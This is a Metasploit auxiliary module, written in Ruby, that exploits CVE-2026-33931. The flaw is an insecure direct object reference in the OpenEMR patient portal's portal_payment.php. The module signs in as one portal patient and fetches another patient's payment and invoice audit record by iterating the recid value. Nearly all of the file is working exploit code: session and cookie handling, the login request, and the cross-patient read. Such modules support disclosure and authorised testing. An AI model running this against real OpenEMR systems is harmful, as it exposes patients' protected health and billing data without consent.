##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR Patient Portal portal_payment.php recid IDOR (Cross-Patient Read)',
        'Description' => %q{
          Insecure direct object reference (CWE-639) in the OpenEMR patient portal
          portal/portal_payment.php. The payment review record is loaded via
          ApplicationTable::getPortalAuditRec($recid) = "SELECT * FROM onsite_portal_activity WHERE
          id = ?" with NO binding to the authenticated portal patient. A logged-in portal patient
          can therefore read any other patient's stored payment/invoice audit record by iterating
          the recid parameter, disclosing cross-patient billing PHI. This module authenticates as a
          portal patient and reads a target recid, confirming that data belonging to a different
          patient is returned. Read-only; no data is modified.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-33931']],
        'DisclosureDate' => '2026-03-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptString.new('USERNAME', [true, 'Portal login username (the attacker patient)', '']),
        OptString.new('PASSWORD', [true, 'Portal password', '']),
        OptString.new('EMAIL', [true, 'Portal patient email (sign-in email, if enforced)', '']),
        OptInt.new('RECID', [true, 'onsite_portal_activity id to read (belongs to another patient)', 1]),
        OptString.new('MARKER', [false, 'Optional string expected from the victim record to assert disclosure', ''])
      ]
    )
  end

  # merge Set-Cookie values from a response into a jar hash (name => value)
  def merge_cookies(jar, res)
    res.get_cookies.to_s.split(';').each do |kv|
      k, v = kv.strip.split('=', 2)
      jar[k] = v if k && !k.empty? && !v.nil?
    end
    jar
  end

  def jar_str(jar)
    jar.map { |k, v| "#{k}=#{v}" }.join('; ')
  end

  def portal_login
    site = datastore['SITE']
    jar = {}
    # 1. seed the portal session (sets the `itsme` flag + App/PortalOpenEMR cookies)
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'portal', 'index.php'),
                           'vars_get' => { 'site' => site })
    return nil unless res

    merge_cookies(jar, res)
    # 2. authenticate (carry the accumulated cookie jar; merge any regenerated session cookie)
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'portal', 'get_patient_info.php'),
      'cookie' => jar_str(jar),
      'vars_post' => { 'uname' => datastore['USERNAME'], 'pass' => datastore['PASSWORD'],
                       'passaddon' => datastore['EMAIL'], 'languageChoice' => '1' }
    )
    unless res
      print_error('No response from portal login')
      return nil
    end
    loc = res.headers['Location'].to_s
    if loc.include?('&w')
      print_error("Portal login failed (#{loc.split('index.php').last})")
      return nil
    end
    merge_cookies(jar, res)
    print_good('Portal login successful')
    jar_str(jar)
  end

  def run
    cookie = portal_login
    return if cookie.nil?

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'portal', 'portal_payment.php'),
      'cookie' => cookie,
      'vars_get' => { 'site' => datastore['SITE'], 'recid' => datastore['RECID'].to_s }
    )
    unless res
      print_error('No response from portal_payment.php')
      return
    end

    body = res.body.to_s
    # the record's table_args (invoice JSON) is reflected into the payment review page
    has_record = body.include?('jsondata') && !body.include?("jsondata=''")
    marker_ok = datastore['MARKER'].to_s.empty? ? nil : body.include?(datastore['MARKER'])

    print_status("GET portal_payment.php?recid=#{datastore['RECID']} as '#{datastore['USERNAME']}' -> HTTP #{res.code}, len=#{body.length}")
    print_status("foreign payment record returned=#{has_record}" + (marker_ok.nil? ? '' : ", victim marker present=#{marker_ok}"))

    confirmed = (marker_ok.nil? ? has_record : marker_ok)
    if confirmed
      print_good('CVE-2026-33931 confirmed - portal patient read another patient\'s payment audit ' \
                 'record by recid (getPortalAuditRec has no patient binding). Cross-patient IDOR (CWE-639).')
      if (i = body.index('jsondata'))
        print_line(body[i, 120])
      end
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: 'portal_payment.php recid cross-patient IDOR')
    else
      print_error('Not confirmed (no foreign record returned for that recid)')
    end
  end
end
